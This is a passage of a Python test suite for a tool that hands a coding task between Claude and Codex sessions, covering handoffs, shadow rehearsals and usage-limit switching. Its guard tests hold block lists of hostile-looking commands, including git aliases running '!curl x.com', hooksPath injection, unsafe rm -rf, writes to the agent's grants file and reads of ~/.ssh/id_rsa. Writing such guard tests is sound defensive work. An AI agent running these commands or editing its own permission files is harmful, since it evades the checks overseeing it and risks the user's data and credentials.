        with quiet():
            baton_run.turn_loop(e, "첫 부탁", True, lambda e, t: None)
            baton_run.turn_loop(e, "둘째 부탁", True, lambda e, t: None)
        self.assertEqual((e.seg()["agent"], e.seg()["takeover"]), ("codex", None))
        self.assertNotIn("resume", self.calls()[4]["argv"])

    def test_a_takeover_that_got_going_keeps_its_session_after_a_later_failure(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),  # the simulated limit comes after this turn
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            HANDOFF_STEP,
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"c.py": "z\n"}, text="2단계"),
            dict(expect="후임자다", ctx=500, text=view_text()),  # Claude shadows Codex
            dict(agent="codex", expect="다른 AI의 새 세션(후임자)", fail=True),  # the confirm call fails once
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, simulate_limit_after=1)
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
            baton_run.turn_loop(e, "둘째", True, lambda e, t: None)
        st, calls = e.state(), self.calls()
        self.assertEqual(st["segments"][1]["takeover"], st["shadows"][0]["session"], "the takeover is still on record")
        self.assertEqual(st["shadows"][1]["verdict"], "unconfirmed")
        self.assertEqual(calls[7]["argv"][calls[7]["argv"].index("resume") + 1], st["shadows"][0]["session"], "the handoff resumes it")

    def test_a_claude_takeover_that_will_not_resume_starts_fresh(self):
        self.set_plan([
            dict(expect="두 단계", ctx=1000, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            HANDOFF_STEP,
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"b.py": "y\n"}, text="2단계\nRELAY: NEXT 3단계"),
            dict(expect="후임자다", ctx=500, text=view_text(state="2단계 끝", next="3단계")),
            dict(agent="codex", expect="다른 AI의 새 세션(후임자)", text="SHADOW: OK"),
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
            dict(expect="방금 리허설한", crash=True),  # the Claude shadow's session will not resume
            dict(expect="이어서 — ", ctx=1000, text="다 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, simulate_limit_after=1)
        with quiet():
            baton_run.turn_loop(e, "두 단계", True, lambda e, t: None)
            baton_run.turn_loop(e, "셋째", True, lambda e, t: None)
            with self.assertRaises(baton_run.CallFailed):
                baton_run.turn_loop(e, "넷째", True, lambda e, t: None)
            baton_run.turn_loop(e, "넷째", True, lambda e, t: None)
        calls = self.calls()
        self.assertIn("--resume", calls[8]["argv"])
        p = prompt_of(calls[9])
        self.assertTrue(p.startswith(baton_run.OPEN_CLAUDE + "넷째") and "방금 리허설한" not in p, p[:60])
        self.assertNotIn("--resume", calls[9]["argv"])

    def test_a_failed_handoff_call_on_a_simulated_limit_switches_on_the_retry(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다"),
            dict(expect="인계서 써 줘", ctx=1300, api_error=True),  # 529 while writing the handoff
            dict(expect="부탁", ctx=1000, text="다시 했다"),
            HANDOFF_STEP,
        ])
        e = self.engine(grow=10 ** 6, simulate_limit_after=1)
        with quiet():
            with self.assertRaises(baton_run.CallFailed):
                baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
        self.assertEqual((e.seg()["agent"], e.state()["segments"][0]["switch"]), ("codex", "simulated-limit"))

    def test_the_content_id_is_unknown_when_git_cannot_stage(self):
        e = self.engine(grow=10 ** 6)
        self.assertTrue(e._tree())
        os.makedirs(f"{self.repo}/sub")
        git(f"{self.repo}/sub", "init", "-q")  # a nested repo without a commit: `git add -A` fails
        self.assertIsNone(e._tree(), "unknown counts as changed, so the DONE gate checks again")

    def test_a_claude_takeover_refused_with_an_error_result_starts_fresh_on_the_retry(self):
        self.set_plan([
            dict(expect="두 단계", ctx=1000, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            HANDOFF_STEP,
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"b.py": "y\n"}, text="2단계\nRELAY: NEXT 3단계"),
            dict(expect="후임자다", ctx=500, text=view_text(state="2단계 끝", next="3단계")),
            dict(agent="codex", expect="다른 AI의 새 세션(후임자)", text="SHADOW: OK"),
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
            dict(expect="방금 리허설한", ctx=1000, api_error=True),  # a resume refused WITH a result: not "lost", still not usable
            dict(expect="이어서 — ", ctx=1000, text="다 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, simulate_limit_after=1)
        with quiet():
            baton_run.turn_loop(e, "두 단계", True, lambda e, t: None)
            baton_run.turn_loop(e, "셋째", True, lambda e, t: None)
            shadow = e.seg()["takeover"]
            with self.assertRaises(baton_run.CallFailed):
                baton_run.turn_loop(e, "넷째", True, lambda e, t: None)
            baton_run.turn_loop(e, "넷째", True, lambda e, t: None)
        calls = self.calls()
        p = prompt_of(calls[9])
        self.assertTrue(p.startswith(baton_run.OPEN_CLAUDE + "넷째") and "방금 리허설한" not in p, p[:60])
        self.assertNotIn("--resume", calls[9]["argv"])
        self.assertEqual((e.seg()["takeover"], e.seg()["takeover_lost"]), (None, shadow))

    def test_simulate_limit_after_zero_is_off(self):
        self.set_plan([dict(expect="부탁", ctx=1000, text="했다")])
        e = self.engine(grow=10 ** 6, simulate_limit_after=0)
        with quiet():
            t = baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
        self.assertEqual((t["simulated"], e.seg()["agent"], e.state()["sim_fired"]), (False, "claude", False))

    def test_guard_review3_cases(self):
        block = ["pnpm -w add lodash", "pnpm -w install", "bun -i install", "npm --loglevel silly install x", "uv --directory web add x",
                 "git -c include.path=/tmp/x.cfg p", "git -c diff.a.textconv=x diff", "git -c filter.a.clean=x add y",
                 "git remote -v show origin", "git remote --verbose update", "git remote prune origin", "git remote set-head origin -a",
                 'git commit -m "a\n# b" && git push', "yarn --cwd web", "yarn --cwd web add lodash", "npm --prefix web install",
                 "pnpm -C web add lodash", "pnpm --filter app add x", "go -C sub get x", "pip --index-url https://x install requests",
                 "git -c core.hooksPath=/tmp/h commit -m x", "git -c core.fsmonitor=x status", "git remote show origin",
                 "git archive --remote=x HEAD", "git lfs pull", "npm x foo", "npm create vite", "npm init vite", "uv tool run ruff", "pip wheel x",
                 "yarn --frozen-lockfile", "yarn --immutable", "git worktree add ../x", "git worktree move a b", "git worktree remove a",
                 "git config alias.p push", "git config --global alias.p '!curl x.com'", "git -c alias.x='!curl x.com' x",
                 "git --config-env alias.x=FOO x", "git --config-env=alias.x=FOO x", "git config core.hooksPath /tmp/h"]
        allow = ["yarn -v", "yarn --help", "git config --get user.name", "git config user.name", "git config --list", "git worktree list",
                 "git -c core.quotepath=false status", "uv run pytest", "uv tool list", "npm init", "npm test", "yarn test", "git remote -v",
                 "git remote show -n origin", "# a comment's apostrophe: don't\ngit status", "git -c user.name=x commit -m y",
                 "git -c color.ui=always log -1", "cargo test update", "npm test -- --grep add", "npm test -- -t update",
                 "go test -run install ./...", "bun test add", "poetry run pytest -k add", "uv run python ledger.py add 5", "pip help install",
                 "git -c diff.noprefix=true diff", "git remote add show https://x", "git remote remove update", "git remote show -n origin"]
        self.assertEqual([c for c in block if relay_guard.why_blocked("Bash", {"command": c}, "/r") in (None, relay_guard.SWEEP)], [])
        self.assertEqual([c for c in allow if relay_guard.why_blocked("Bash", {"command": c}, "/r")], [])

    def test_removing_a_temp_dir_this_command_made_is_allowed(self):
        allow = ['D=$(mktemp -d); export APP_DATA=$D/d.json; python3 app.py list; rm -rf "$D"', "d=$(mktemp -d) && python3 x.py && rm -rf $d",
                 "T=`mktemp -d`; rm -r $T", 'D=$(mktemp -d); rm -rf "$D/sub"']
        block = ['T=$(mktemp -d); rm -r ${T}', 'rm -rf "$D"', 'D=$(mktemp -d); rm -rf $D/..', 'D=$(mktemp -d); D=/; rm -rf $D', 'X=$(pwd); rm -rf $X',
                 'D=$(mktemp -d); rm -rf $E']
        self.assertEqual([c for c in allow if relay_guard.why_blocked("Bash", {"command": c}, "/r")], [])
        self.assertEqual([c for c in block if not relay_guard.why_blocked("Bash", {"command": c}, "/r")], [])

    def test_reading_the_runners_state_is_allowed_writing_it_is_not(self):
        allow = ["ls -a .baton .omc; sed -n 1,60p tests/test_app.py", "cat .baton/pack.md", "sed -n 1,5p .baton/pack.md",
                 "grep -r x .baton", "head .baton/relay-state.json"]
        block = ["cat x > .baton/relay-grants.json", "cat a>.baton/relay-grants.json", "sed -i s/a/b/ .baton/relay-state.json",
                 "echo {} > .baton/relay-grants.json", "rm -rf .baton", "cp x .baton/relay-grants.json", "tee .baton/relay-grants.json"]
        self.assertEqual([c for c in allow if relay_guard.why_blocked("Bash", {"command": c}, "/r")], [])
        self.assertEqual([c for c in block if not relay_guard.why_blocked("Bash", {"command": c}, "/r")], [])

    def test_a_shadow_reads_only_inside_the_repo(self):
        so, r = relay_guard.shadow_outside, self.repo
        out = [("Read", {"file_path": "/etc/hosts"}), ("Read", {"file_path": f"{r}/../x"}), ("Read", {"file_path": "~/.ssh/id_rsa"}),
               ("Glob", {"pattern": "../*"}), ("Glob", {"pattern": "*.py", "path": "/etc"}), ("Grep", {"pattern": "x", "path": os.path.expanduser("~")})]
        inside = [("Read", {"file_path": f"{r}/notes.txt"}), ("Read", {"file_path": "notes.txt"}), ("Glob", {"pattern": "**/*.py"}),
                  ("Grep", {"pattern": "x"}), ("Grep", {"pattern": "../x", "path": r}), ("Bash", {"command": "cat /etc/hosts"})]
        self.assertEqual([x for x in out if not so(*x, r)], [])
        self.assertEqual([x for x in inside if so(*x, r)], [])
        d = f"{r}/.baton"
        os.makedirs(d, exist_ok=True)
        ev = json.dumps({"tool_name": "Read", "tool_input": {"file_path": "/etc/hosts"}})
        hook = lambda **kv: subprocess.run([sys.executable, f"{H}/relay_guard.py"], input=ev, capture_output=True, text=True,
                                           env=dict(os.environ, BATON_RELAY_DIR=d, **kv)).stdout
        said = hook(BATON_RELAY_SHADOW="1")
        self.assertIn('"deny"', said)
        self.assertIn("마지막 줄에 JSON", said, "the shadow is told to go on and answer, not to end its turn")
        self.assertFalse(os.path.exists(f"{d}/relay-denials.jsonl"), "nothing to ask the person about")
        self.assertEqual(hook(), "", "the working agent may still read outside the repo")


class Modes(Base):
    """v0.3.2: --shadow-at switch, --solo, and the ~/.codex watch."""

    def test_solo_the_shadow_is_a_fresh_claude_and_takes_over_at_a_context_switch(self):
        self.set_plan([
            dict(expect="두 단계", ctx0=1000, ctx=1200, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),  # 1200 > 1000 + 100
            dict(expect="후임자다", ctx=500, text=view_text()),
            dict(expect="같은 AI의 새 세션(후임자)", ctx=1200, text="SHADOW: OK"),
            HANDOFF_STEP,
            dict(expect="방금 리허설한", ctx0=900, ctx=950, text="다 했다\nRELAY: DONE", tools=[WRITE("b.py")]),
            dict(expect="후임자다", ctx=500, text=view_text(state="끝")),
            dict(expect="같은 AI의 새 세션(후임자)", ctx=950, text="SHADOW: OK"),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("두 단계"), "--grow", "100", "--shadow", "--solo")
        st, calls = self.state(), self.calls()
        self.assertEqual((rc, st["status"], [s["switch"] for s in st["segments"]]), (0, "done", ["context", "done"]), out)
        self.assertEqual({c["agent"] for c in calls}, {"claude"}, "no Codex at all")
        a = calls[1]["argv"]
        self.assertEqual((a[a.index("--tools") + 1], "--resume" in a), ("Read,Glob,Grep", False))
        self.assertEqual(st["segments"][1]["takeover"], st["shadows"][0]["session"])
        a = calls[4]["argv"]
        self.assertEqual(a[a.index("--resume") + 1], st["shadows"][0]["session"], "the rehearsed session goes on with the work")

    def test_solo_a_limit_stops_the_run_with_the_work_kept(self):
        self.set_plan([dict(expect="부탁", ctx=1000, text="했다\nRELAY: NEXT 둘", tools=[WRITE("a.py")])])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("부탁"), "--grow", "100000", "--solo",
                                "--simulate-limit-after", "1")
        st = self.state()
        self.assertEqual(rc, 1, out)
        self.assertTrue(st["status"].startswith("stopped: Claude 모의 한도 — 한 회사 모드"), st["status"])
        self.assertIn("a.py", set(git(self.repo, "log", "--name-only", "--format=", f"{self.main_sha}..HEAD").splitlines()))
        self.assertEqual({c["agent"] for c in self.calls()}, {"claude"})

    def test_shadow_at_switch_rehearses_once_on_the_whole_segment_and_takes_over(self):
        self.set_plan([
            dict(expect="두 단계", ctx=1000, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),  # no shadow per paragraph
            dict(expect="계속해서", ctx=1000, text="2단계\nRELAY: NEXT 3단계", tools=[WRITE("b.py")]),  # simulated limit
            HANDOFF_STEP,
            dict(agent="codex", expect="이번 구간에서 바뀐 코드", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"c.py": "z\n"}, text="다 했다\nRELAY: DONE"),
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("두 단계"), "--grow", "100000", "--shadow",
                                "--shadow-at", "switch", "--simulate-limit-after", "2")
        st, calls = self.state(), self.calls()
        self.assertEqual((rc, st["status"]), (0, "done"), out)
        self.assertEqual([(x["paragraph"], x["by"], x["verdict"]) for x in st["shadows"]], [("switch", "codex", "ok")])
        p = prompt_of(calls[3])
        self.assertTrue("a.py" in p and "b.py" in p, "the whole segment's diff, not one paragraph")
        a = calls[5]["argv"]
        self.assertEqual(a[a.index("resume") + 1], st["shadows"][0]["session"])
        self.assertIn("c.py", st["segments"][1]["committed"])

    def test_shadow_at_switch_after_a_real_limit_hands_over_without_a_confirm_turn(self):
        self.set_plan([
            dict(expect="첫 부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            dict(expect="둘째 부탁", ctx=1000, limited=True),
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"c.py": "z\n"}, text="또 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, shadow_at="switch")
        with quiet():
            baton_run.turn_loop(e, "첫 부탁", True, lambda e, t: None)
            baton_run.turn_loop(e, "둘째 부탁", True, lambda e, t: None)
        st, calls = e.state(), self.calls()
        self.assertEqual([(x["paragraph"], x["verdict"]) for x in st["shadows"]], [("switch", "rehearsed")])
        self.assertEqual(len(calls), 4, "no confirm call to a limited Claude")
        a = calls[3]["argv"]
        self.assertEqual(a[a.index("resume") + 1], st["shadows"][0]["session"])
        self.assertIn("둘째 부탁", prompt_of(calls[3]))

    def test_the_runner_records_which_call_touched_the_persons_codex_home(self):
        dot, saved = f"{self.tmp}/dotcodex", baton_run.DOT_CODEX
        os.makedirs(f"{dot}/tmp")
        wr(f"{dot}/models_cache.json", "a")
        baton_run.DOT_CODEX = dot
        try:
            self.set_plan([
                dict(expect="하나", ctx=1000, text="했다", tools=[WRITE("a.py")]),
                dict(agent="codex", expect="후임자다", writes={f"{dot}/tmp/arg0-x": "x"}, text=view_text()),  # this call touches it
                dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: OK"),
                dict(expect="둘", ctx=1000, text="됐다"),
            ])
            e = self.engine(grow=10 ** 6, shadow=True)
            with quiet():
                baton_run.turn_loop(e, "하나", True, lambda e, t: None)
                os.utime(f"{dot}/models_cache.json", (1, 1))  # another program, between calls
                baton_run.turn_loop(e, "둘", True, lambda e, t: None)
            st = e.state()
            self.assertIn("tmp/arg0-x", st["shadows"][0]["dot_codex_during"])
            self.assertEqual([list(x["changed"]) for x in st["dot_codex_between"]], [["models_cache.json"]])
            self.assertEqual(st["dot_codex_between"][0]["changed"]["models_cache.json"], 1_000_000_000, "with the new mtime")
            self.assertEqual(st["segments"][0]["chunks"][0]["dot_codex_during"], {}, "nothing changed while the first work call ran")
        finally:
            baton_run.DOT_CODEX = saved

    def test_arm_d_flow_two_switches_two_rehearsals_two_takeovers(self):
        self.set_plan([
            dict(expect="두 단계", ctx=1000, text="1단계\nRELAY: NEXT 2단계", tools=[WRITE("a.py")]),  # simulated limit after 1
            HANDOFF_STEP,
            dict(agent="codex", expect="이번 구간에서 바뀐 코드", text=view_text()),
            dict(expect="이번 구간의 바뀐 코드만", ctx=1000, text="SHADOW: OK"),
            dict(agent="codex", expect="이제 네가 이어받는다", writes={"b.py": "y\n"}, text="2단계\nRELAY: NEXT 3단계"),
            dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"}),
            dict(expect="이번 구간에서 바뀐 코드", ctx=500, text=view_text(state="2단계 끝")),  # Claude rehearses the back switch
            dict(agent="codex", expect="다른 AI의 새 세션(후임자)", text="SHADOW: OK"),
            dict(expect="방금 리허설한", ctx=1000, text="다 했다\nRELAY: DONE", tools=[WRITE("c.py")]),
            HANDOFF_STEP,
        ])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("두 단계"), "--grow", "100000", "--shadow-at", "switch",
                                "--simulate-limit-after", "1")
        st, calls = self.state(), self.calls()
        self.assertEqual((rc, st["status"], [s["switch"] for s in st["segments"]]), (0, "done", ["simulated-limit", "back", "done"]), out)
        self.assertEqual([(x["by"], x["verdict"]) for x in st["shadows"]], [("codex", "ok"), ("claude", "ok")])
        self.assertEqual([s["takeover"] for s in st["segments"]], [None, st["shadows"][0]["session"], st["shadows"][1]["session"]])
        self.assertIn("그림자 후임자(Codex): 바로 이어받을 수 있음", out, "the switch notice carries the rehearsal's result")

    def test_a_confirm_turn_that_breaks_the_handoff_and_hits_a_limit_gets_the_handoff_restored(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),  # simulated limit after 1
            HANDOFF_STEP,
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, limited=True, tools=[WRITE("HANDOFF.md", "# 깨짐\n")]),
            dict(agent="codex", expect="이제 네가 이어받는다", text="이어서 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, shadow_at="switch", simulate_limit_after=1)
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
            baton_run.turn_loop(e, "둘째", True, lambda e, t: None)
        st = e.state()
        self.assertTrue(st["shadows"][0]["handoff_restored"])
        self.assertEqual(rd(f"{self.repo}/HANDOFF.md"), HANDOFF_OK, "the handoff that passed the check is back")
        self.assertEqual(git(self.repo, "show", "HEAD:HANDOFF.md") + "\n", HANDOFF_OK, "and committed")
        self.assertEqual(len(self.calls()), 5, "no fix call to the limited Claude")

    def test_a_handoff_call_at_a_real_limit_gets_no_confirm_and_no_claude_shadow(self):
        self.set_plan([
            dict(expect="부탁", ctx0=1000, ctx=1200, text="했다", tools=[WRITE("a.py")]),  # rule A: Claude -> Claude
            dict(expect="인계서 써 줘", ctx=1300, limited=True),  # the handoff call hits a real limit
        ])
        e = self.engine(grow=100, shadow=True, shadow_at="switch")
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
        st = e.state()
        self.assertEqual([(x["by"], x["verdict"], x["why"]) for x in st["shadows"]], [("claude", "skipped", "Claude is at its usage limit")])
        self.assertEqual(len(self.calls()), 2, "neither a Claude shadow nor a confirm turn walked into the limit")

    def test_a_simulated_switch_whose_handoff_call_hits_a_real_limit_hands_over_without_a_confirm_turn(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),  # simulated limit after 1
            dict(expect="인계서 써 줘", ctx=1300, limited=True),  # ... and the handoff call meets the real one
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(agent="codex", expect="이제 네가 이어받는다", text="이어서 했다"),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, shadow_at="switch", simulate_limit_after=1)
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
            baton_run.turn_loop(e, "둘째", True, lambda e, t: None)
        self.assertEqual([(x["by"], x["verdict"]) for x in e.state()["shadows"]], [("codex", "rehearsed")])
        self.assertEqual(len(self.calls()), 4, "no confirm turn sent to the limited Claude")

    def test_a_confirm_turn_that_breaks_the_handoff_gets_one_fix_and_both_checks_are_kept(self):
        self.set_plan([
            dict(expect="부탁", ctx=1000, text="했다", tools=[WRITE("a.py")]),
            HANDOFF_STEP,
            dict(agent="codex", expect="후임자다", text=view_text()),
            dict(expect="다른 AI의 새 세션(후임자)", ctx=1000, text="SHADOW: FILLED 1 FIXED 0", tools=[WRITE("HANDOFF.md", "# 깨짐\n")]),
            dict(expect="인계서 검사를 통과하지 못했다", ctx=1000, text="고쳤다", tools=[WRITE("HANDOFF.md", HANDOFF_OK)]),
        ])
        e = self.engine(grow=10 ** 6, shadow=True, shadow_at="switch", simulate_limit_after=1)
        with quiet():
            baton_run.turn_loop(e, "부탁", True, lambda e, t: None)
        s1 = e.state()["segments"][0]
        self.assertEqual((s1["check"]["rc"], s1["check"]["fix_asked"]), (0, False), "the switch's own gate result is kept")
        self.assertEqual((s1["check_after_shadow"]["rc"], s1["check_after_shadow"]["fix_asked"]), (0, True))

    def test_model_and_effort_reach_every_claude_call(self):
        self.set_plan([dict(expect="부탁", ctx=1000, text="했다\nRELAY: DONE"), HANDOFF_STEP])
        rc, out = self.run_main("run", "--repo", self.repo, "--task", self.task("부탁"), "--grow", "100000", "--solo", "--model", "haiku",
                                "--effort", "low")
        self.assertEqual(rc, 0, out)
        for c in self.calls():
            a = c["argv"]
            self.assertEqual((a[a.index("--model") + 1], a[a.index("--effort") + 1]), ("haiku", "low"))
        self.assertEqual(self.state()["model_effort"], ["haiku", "low"])

    def test_a_codex_home_entry_that_vanishes_mid_scan_does_not_hide_the_rest(self):
        dot, saved, real = f"{self.tmp}/dotcodex", baton_run.DOT_CODEX, os.scandir
        os.makedirs(dot)
        for n in ("a", "b", "c"):
            wr(f"{dot}/{n}", n)

        class Gone:
            name = "b"
            path = f"{dot}/b"

            def stat(self, follow_symlinks=True):
                raise FileNotFoundError(self.path)

            def is_dir(self, follow_symlinks=True):
                return False

        @contextlib.contextmanager
        def scan(path):
            with real(path) as it:
                yield [Gone()] + [x for x in it if x.name != "b"]  # the vanishing entry first: the rest must still be read
        baton_run.DOT_CODEX = dot
        try:
            os.scandir = scan
            self.assertEqual(sorted(baton_run.codex_snapshot()), ["a", "c"])
        finally:
            os.scandir, baton_run.DOT_CODEX = real, saved


class Design1128(Base):
    """Design notes 11-28, first batch: P1 threshold + turns left, P4 lean sessions, P5 usage windows, P9 inner turn-back."""

    def test_p1_default_grow_is_the_models_optimum(self):
        self.assertEqual(baton_run.GROW, 79000)
        e = baton_run.Engine(self.repo, self.stage)
        self.assertEqual((e.grow, e.state()["grow"]), (79000, 79000))

    def test_p1_turns_left_is_read_from_the_last_line_only(self):
        r = baton_run.remaining
        self.assertEqual(r(dict(text="1단계 끝\nRELAY: NEXT 2단계 (남은 턴 약 12)")), 12)
        self.assertEqual(r(dict(text="RELAY: NEXT step 2 (turns left: 5)")), 5)
        self.assertEqual(r(dict(text="RELAY: NEXT 남은 턴 3개 정리 (남은 턴 약 20)")), 20, "the last match")
        self.assertIsNone(r(dict(text="RELAY: NEXT 2단계")), "no estimate")
        self.assertIsNone(r(dict(text="(남은 턴 약 12)\n끝")), "not the RELAY line")
        self.assertIsNone(r(dict(text="")))

    def test_p1_the_agents_turns_left_is_recorded_but_does_not_hold_a_switch_back(self):
        w = [dict(tool="Write", input=dict(file_path="a.py", content="x\n"))]  # a tool call: the last message carries ctx, not ctx0
        self.set_plan([dict(ctx0=1000, ctx=200000, tools=w, text="1단계\nRELAY: NEXT 2단계 (남은 턴 약 3)"), HANDOFF_STEP])
        e = self.engine(grow=79000)
        t = e.send("두 단계")
        self.assertEqual(t["left"], 3, "kept on the chunk, to check the estimates after release")
        self.assertIn("새 세션", e.maybe_switch(t), "review 11-28: a small estimate kept saying 3 would defer the switch without end")

    def test_p1_without_an_estimate_the_threshold_alone_decides(self):
        w = [dict(tool="Write", input=dict(file_path="a.py", content="x\n"))]
        self.set_plan([dict(ctx0=1000, ctx=200000, tools=w, text="1단계\nRELAY: NEXT 2단계"), HANDOFF_STEP])
        e = self.engine(grow=79000)
        self.assertIn("새 세션", e.maybe_switch(e.send("두 단계")))

    def test_p4_sessions_are_lean_unless_full_env(self):
        wr(baton_run.USER_SETTINGS, json.dumps({"enabledPlugins": {"oh-my-claudecode@omc": True, "off@x": False, "baton@baton": True}}))
        self.set_plan([dict(ctx=1000, init=dict(tools=["Bash", "Read"], skills=["a"], mcp_servers=[])), dict(ctx=1000)])
        e = self.engine()
        t = e.send("일")
        a = self.calls()[0]["argv"]
        self.assertEqual(a[a.index("--tools") + 1], baton_run.LEAN_TOOLS)
        self.assertIn("--strict-mcp-config", a)
        self.assertIn("Skill", baton_run.LEAN_TOOLS.split(","), "the handoff is written through the baton skill")
        self.assertNotIn("Task", baton_run.LEAN_TOOLS.split(","), "0 uses in the trials, not in --allowedTools")
        self.assertEqual(json.loads(rd(e.settings))["enabledPlugins"], {"baton@baton": False, "oh-my-claudecode@omc": False})
        self.assertEqual(t["env"], dict(tools=2, skills=1, mcp_servers=0, plugins=0, agents=0, own_plugins=[]), "what the session loaded is kept")
        e2 = self.engine(full_env=True)
        e2.send("일")
        a = self.calls()[1]["argv"]
        self.assertNotIn("--tools", a)
        self.assertNotIn("--strict-mcp-config", a)
        self.assertEqual(json.loads(rd(e2.settings))["enabledPlugins"], {"baton@baton": False})

    def test_user_settings_follow_claude_config_dir(self):
        def paths(**kv):
            e = {k: v for k, v in os.environ.items() if k != "CLAUDE_CONFIG_DIR"}
            r = subprocess.run([sys.executable, "-c", "import baton_run as b, json; print(json.dumps([b.USER_SETTINGS, b.WATCH]))"],
                               cwd=os.path.dirname(baton_run.__file__), env=dict(e, **kv), capture_output=True, text=True, check=True)
            return json.loads(r.stdout)
        self.assertEqual(paths(), ["~/.claude/settings.json", ["~/.claude/settings.json", "~/.claude/plugins/installed_plugins.json",
                                                               "~/.codex/config.toml"]])
        self.assertEqual(paths(CLAUDE_CONFIG_DIR="/x/cfg"), ["/x/cfg/settings.json", ["/x/cfg/settings.json",
                                                             "/x/cfg/plugins/installed_plugins.json", "~/.codex/config.toml"]])

    def test_p4_an_unreadable_user_settings_file_turns_nothing_off(self):
        wr(baton_run.USER_SETTINGS, "{not json")
        self.assertEqual(baton_run.user_plugins(), [])

    def test_p5_the_fullest_window_over_90_percent_counts(self):
        nl = baton_run.near_limit
        self.assertIsNone(nl(dict(rate={"five_hour": dict(u=0.5, at=1), "seven_day": dict(u=0.95, at=2)})), "7-day: 0.97, not 0.90")
        self.assertEqual(nl(dict(rate={"five_hour": dict(u=0.5, at=1), "seven_day": dict(u=0.97, at=2)})), ("seven_day", 0.97, 2))
        self.assertEqual(nl(dict(rate={"five_hour": dict(u=0.97, at=10), "seven_day": dict(u=0.98, at=500)})), ("seven_day", 0.98, 500))
        self.assertEqual(nl(dict(rate={"five_hour": dict(u=0.99, at=10), "seven_day": dict(u=0.97, at=500)}))[2], 500,
                         "two hot windows: wait for the later one, or it comes back and switches again")
        self.assertIsNone(nl(dict(rate={"five_hour": dict(u=0.89, at=1)})))
        self.assertIsNone(nl(dict(rate={})))
        self.assertIsNone(nl(dict()))

    def test_p5_near_the_limit_claude_writes_the_handoff_goes_to_codex_and_waits_for_the_window(self):
        at = int(time.time()) + 3600
        self.set_plan([dict(ctx=1000, rate={"five_hour": {"utilization": 0.93, "resetsAt": at, "status": "allowed"},
                                            "seven_day": {"utilization": 0.5, "resetsAt": at + 99, "status": "allowed"}}),
                       HANDOFF_STEP,
                       dict(agent="codex", expect="HANDOFF.md를 먼저 읽고", writes={"b.py": "x\n"}),
                       dict(agent="codex", expect="HANDOFF.md를 지금 상태에 맞게", writes={"HANDOFF.md": HANDOFF_OK + "- codex\n"})])
        e = self.engine(grow=10 ** 6)
        t = e.send("일")
        self.assertEqual(t["rate"]["five_hour"], dict(u=0.93, at=at), "the window is kept on the chunk")
        self.assertIn("Codex로", e.maybe_switch(t))
        first = e.state()["segments"][0]
        self.assertEqual((first["switch"], first["handoff"]), ("near-limit", "written by claude on request"))
        self.assertEqual(e.state()["claude_ready_at"], at)
        self.assertIsNone(e.maybe_switch(e.send("계속")), "the window is not open yet: stay on Codex (codex_turns=1 would go back)")
        e.st["claude_ready_at"] = time.time() - 1
        self.assertIn("Claude로", e.maybe_switch(e.seg()["chunks"][-1]))

    def test_p5_solo_writes_the_handoff_sleeps_until_the_window_opens_then_starts_fresh(self):
        at = int(time.time()) + 100
        self.set_plan([dict(ctx=1000, rate={"five_hour": {"utilization": 0.95, "resetsAt": at}}), HANDOFF_STEP])
        e = self.engine(grow=10 ** 6, solo=True)
        slept = []
        e.sleep = slept.append
        n = e.maybe_switch(e.send("일"))
        self.assertIn("새 세션", n)
